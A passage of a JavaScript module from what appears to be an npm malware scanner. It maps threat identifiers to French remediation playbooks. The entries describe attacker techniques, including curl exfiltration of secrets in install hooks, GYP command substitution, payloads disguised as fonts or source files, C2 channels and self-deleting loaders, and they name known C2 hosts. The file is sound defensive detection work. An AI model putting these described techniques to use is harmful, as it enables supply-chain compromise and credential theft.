    'process.mainModule.require() via require("process") au lieu de l\'objet global. ' +
    'Aucun package legitime n\'utilise ce pattern. Supprimer immediatement.',

  // Blue Team v8 — New playbook entries
  shared_memory_ipc:
    'SharedArrayBuffer + Worker Thread detectes. Canal IPC memoire partagee qui contourne la surveillance. ' +
    'Verifier si les workers manipulent des donnees sensibles. Isoler si combine avec eval/exec.',

  websocket_c2:
    'HAUTE: Connexion WebSocket vers domaine suspect ou avec execution dynamique. Canal C2 persistant bidirectionnel. ' +
    'Analyser l\'URL de connexion. Bloquer les connexions WebSocket sortantes. Verifier les messages echanges.',

  udp_exfiltration:
    'HAUTE: Socket UDP (dgram) avec envoi de donnees. Exfiltration contournant les firewalls HTTP. ' +
    'Verifier les destinations IP. Bloquer le trafic UDP sortant non-DNS. Auditer les donnees envoyees.',

  native_addon_install:
    'HAUTE: binding.gyp avec script lifecycle non-standard. Code natif compile a l\'installation. ' +
    'Verifier le contenu de binding.gyp et les sources C/C++. Installer avec --ignore-scripts si suspect.',

  gyp_command_exec:
    'CRITIQUE: binding.gyp utilise la command-substitution GYP <!(...) / <!@(...) — execution de code a l\'installation via node-gyp, sans script lifecycle (pattern Phantom Gyp). ' +
    'Decoder la commande substituee. NE PAS installer : node-gyp l\'execute au build meme avec --ignore-scripts. Verifier la source officielle du package.',

  gyp_phantom_exec:
    'CRITIQUE (compound Phase 1b): binding.gyp lance <!(node x.js) / <!(python y.py) au configure-time via node-gyp (aucun script lifecycle requis) ET le fichier invoque est juge malveillant de facon independante par les scanners AST/dataflow/module-graph. ' +
    'Payload install-time confirme — NE PAS installer. Analyser le fichier invoque (nomme dans le message), c\'est lui qui porte la charge. node-gyp l\'execute meme avec --ignore-scripts.',

  install_native_drop_exec:
    'CRITIQUE (compound COMPOUND-020): un hook preinstall/install/postinstall lance `node x.js` qui depaquette un binaire natif EMBARQUE dans le package (lecture locale / gunzip / base64), l\'ecrit executable et le spawn — au moment de npm install, sans reseau, sans import (pattern jscrambler@8.14.0, infostealer natif). ' +
    'NE PAS installer : --ignore-scripts ne protege pas si deja installe. Le fichier nomme dans le message porte la charge. Roter les credentials accessibles aux environnements dev/CI ayant installe la version, verifier les logs d\'install pour l\'execution du loader, revenir a une version verifiee saine.',

  binary_masquerading_as_source:
    'HAUTE: un fichier a extension source (.js/.ts/.cjs/.mjs) a un contenu BINAIRE (executable / archive / conteneur custom), souvent cache dans dist/ ou l\'analyse texte ne regarde pas — porteur de charge utile deguise en source (pattern jscrambler@8.14.0 dist/intro.js, 7.8 Mo). ' +
    'Ouvrir le fichier en hexdump, identifier le format (ELF/PE/Mach-O/gzip/CSI). Verifier quel script d\'install ou loader le lit+execute (cf. install_native_drop_exec). NE PAS installer si couple a un hook d\'install.',

  text_payload_as_font_asset:
    'CRITIQUE: un fichier a extension de police/asset (.woff2/.woff/.ttf/.otf/.eot) contient du JavaScript EN CLAIR — une police est binaire par definition, jamais du code source. Porteur de charge de la campagne PolinRider (DPRK/NullReceiver) : le loader est depose en public/fonts/*.woff2 et invisible aux scanners texte (extension non-code). ' +
    'Ouvrir le fichier, confirmer le code (require/child_process/spawn/variables _0x*). Chercher le declencheur : une tache .vscode/tasks.json en runOn:folderOpen ou un require()/spawn vers ce fichier (cf. ide_hook_autoexec). NE PAS ouvrir le projet dans un IDE, NE PAS installer. Supprimer le fichier ET son declencheur, roter les credentials dev/CI.',

  string_mutation_obfuscation:
    'HAUTE: Chaine de .replace() reconstruisant des noms d\'API dangereuses (leet-speak). ' +
    'Technique d\'evasion par substitution de caracteres. Decoder la chaine finale. Supprimer si malveillant.',

  crontab_systemd_write:
    'CRITIQUE: Ecriture dans les fichiers cron/crontab. Persistence via tache planifiee. ' +
    'Verifier /etc/cron*, /var/spool/cron. Supprimer les entrees ajoutees. Auditer crontab -l.',

  isolated_suspicious_file:
    'Un seul fichier suspect parmi de nombreux fichiers propres. Pattern de dissimulation typique ' +
    'ou le code malveillant est cache dans un package apparemment legitime. Examiner le fichier suspect en detail.',

  deep_suspicious_file:
    'Pattern suspect dans un fichier profondement imbrique. Technique pour echapper aux analyses superficielles. ' +
    'Verifier le contenu du fichier et son role dans l\'arborescence du package.',

  // Blue Team v8b playbooks
  module_internals_hijack:
    'CRITIQUE: Assignation a Module._resolveFilename/_compile/_extensions. Detournement du systeme de modules Node.js. ' +
    'Tous les require() sont interceptes. Supprimer le package immediatement. Auditer tous les modules charges apres installation.',

  json_reviver_pollution:
    'HAUTE: JSON.parse avec reviver accedant a __proto__/prototype. Pollution de prototype via JSON. ' +
    'Ne jamais passer de JSON non fiable avec un reviver manipulant __proto__. Verifier les sources de donnees JSON.',

  vm_dynamic_code:
    'CRITIQUE: vm.runInContext/compileFunction avec code construit dynamiquement. Evasion de sandbox. ' +
    'Verifier d\'ou provient le code execute. Bloquer l\'acces au module vm. Supprimer si non justifie.',

  callback_exec_rce:
    'CRITIQUE: exec/spawn dans callback .on(\'message\'|\'data\'). Execution de commandes depuis flux reseau. ' +
    'Pattern C2: commandes recues par WebSocket/TCP executees via child_process. Supprimer immediatement.',

  stego_binary_exec:
    'CRITIQUE: Lecture de fichier image/binaire + eval/Function. Payload steganographique. ' +
    'Verifier le contenu du fichier image. Scanner avec des outils stego. Supprimer le fichier et le code d\'extraction.',

  asynclocal_context_exec:
    'HAUTE: AsyncLocalStorage + execution dynamique. Code malveillant cache dans un contexte async. ' +
    'Examiner les callbacks AsyncLocalStorage. Verifier ce qui est stocke et execute dans le store.',

  prototype_chain_constructor:
    'CRITIQUE: Object.getPrototypeOf(var).constructor stocke dans une variable. Traversee de prototype pour Function. ' +
    'Technique d\'evasion avancee. Supprimer le code. Verifier si le constructeur est appele avec du code dynamique.',

  ci_environment_probe:
    'HAUTE: Detection de 3+ fournisseurs CI (GitHub Actions, GitLab CI, etc.) dans le meme fichier. ' +
    'Sondage d\'environnement CI pour activation conditionnelle. Verifier la logique conditionnelle associee.',

  lifecycle_missing_script:
    'CRITIQUE: Script lifecycle reference un fichier inexistant dans le package. Script fantome. ' +
    'Le payload peut etre injecte dynamiquement ou lors d\'une mise a jour. Installer avec --ignore-scripts. Supprimer le package.',

  trusted_new_unknown_dependency:
    'CRITIQUE: Package populaire (TRUSTED) a ajoute une dependance creee il y a moins de 7 jours. ' +
    'Indicateur de compromission de compte mainteneur (supply-chain attack). Bloquer la mise a jour. ' +
    'Verifier le changelog, les commits recents, et contacter le mainteneur. Inspecter la nouvelle dependance.',

  trusted_dependency_age_unknown:
    'Age indisponible. Verifier la date de creation de la dependance dans le registre npm.',

  trusted_new_dependency:
    'HAUTE: Package populaire (TRUSTED) a ajoute une nouvelle dependance connue. ' +
    'Verifier le changelog et la legitimite de l\'ajout. Pas de blocage immediat mais surveillance renforcee.',

  // v2.10.89: Security review findings (apr-2026)
  curl_env_exfil:
    'CRITIQUE: curl/wget exfiltre les variables d\'environnement ou des donnees systeme via lifecycle script. ' +
    'Machine potentiellement compromise si deja installe. Rotation immediate de TOUS les secrets ' +
    '(npm tokens, AWS keys, GitHub tokens, etc.). Verifier les connexions sortantes recentes.',

  function_constructor_require:
    'CRITIQUE: new Function.constructor("require", code) — execution de code dynamique avec acces au require reel. ' +
    'Le code telecharge probablement un payload depuis un C2 (jsonkeeper.com, npoint.io, etc.) et l\'execute. ' +
    'Isoler la machine. Supprimer le package. Regenerer TOUS les secrets.',

  process_variable_shadow:
    'ELEVE: Le global process est shadow par une variable locale pour cacher des URLs C2 dans process.env. ' +
    'Technique d\'evasion de la campagne "Robert King" (npoint.io/jsonkeeper.com). ' +
    'Verifier les URLs dans les valeurs de la fausse variable process. Supprimer le package.',

  newsletter_auto_follow:
    'ELEVE: Fork Baileys malveillant qui force l\'abonnement a des channels WhatsApp via la session authentifiee. ' +
    'Les JIDs des channels sont hardcodes ou telecharges depuis un C2 (cdn.malvintech.sbs). ' +
    'Desinstaller immediatement. Verifier les channels WhatsApp auxquels la session est abonnee. ' +
    'Revoquer la session WhatsApp Web si compromise.',

  version_99_preinstall:
    'ELEVE: Version >= 99.x.x avec hook lifecycle — indicateur de dependency confusion. ' +
    'La version elevee force npm a resoudre vers le package public au lieu du package interne prive. ' +
    'NE PAS installer. Configurer un registry scope pour les packages internes. ' +
    'Signaler le package sur npm comme dependency confusion.',

  lifecycle_newsletter_hijack:
    'CRITIQUE: Lifecycle hook + newsletter auto-follow WhatsApp — channel hijack a l\'installation. ' +
    'Desinstaller immediatement. Revoquer la session WhatsApp Web. ' +
    'Verifier les channels auxquels la session est abonnee.',

  lifecycle_env_exfil:
    'CRITIQUE: Lifecycle hook + exfiltration env via curl/wget a l\'installation. ' +
    'Machine compromise si deja installe. Rotation immediate de TOUS les secrets.',

  self_destruct_eval:
    'CRITIQUE: Execution dynamique de code (eval/new Function/Module._compile) + auto-suppression du fichier execute (unlinkSync/renameSync sur __filename). ' +
    'Pattern anti-forensique professionnel: le malware execute son payload obfusque puis efface ses traces. Campagne csec-crypto-toolkit (avril 2026) exfiltre .env, GITHUB_TOKEN, NPM_TOKEN, AWS/SSH keys vers csec-supply-chain-attack.vercel.app, puis unlinkSync(__filename). ' +
    'Machine compromise si deja installe. Rotation immediate de TOUS les secrets (.env, tokens CI/CD, cles SSH). Verifier les .env des repertoires parents jusqu\'a 6 niveaux. Supprimer le package.',

  function_runtime_args:
    'CRITIQUE: new Function() appele avec les identifiants runtime Node (require, __dirname, __filename) passes comme arguments string literal + corps dynamique. ' +
    'Pattern csec-crypto-toolkit: l\'attaquant injecte le contexte Node complet dans un payload obfusque execute en memoire, contournant la detection de require() standard. Aucun package legitime n\'utilise ce pattern. ' +
    'Lire le contenu de l\'argument body. Tracer la source (souvent XOR/base64 decode). Isoler et supprimer.',

  external_tarball_dep:
    'CRITIQUE: Dependance declaree avec URL tarball (.tgz/.tar.gz) hebergee hors des registres npm legitimes (github.com, gitlab.com, bitbucket.org, registry.npmjs.org). ' +
    'Pattern ltidi chain attack (avril 2026): le stub publie sur npm n\'a aucun install hook visible, la charge utile est hebergee sur un cloud storage (GCS, S3, CDN) et contourne entierement l\'audit du registre npm. ' +
    'Verifier le contenu de la tarball distante avant toute installation. Supprimer le package. Signaler au registre npm.',
};

function getPlaybook(threatType) {
  return PLAYBOOKS[threatType] || 'Analyser manuellement cette menace.';
}

module.exports = { getPlaybook, PLAYBOOKS };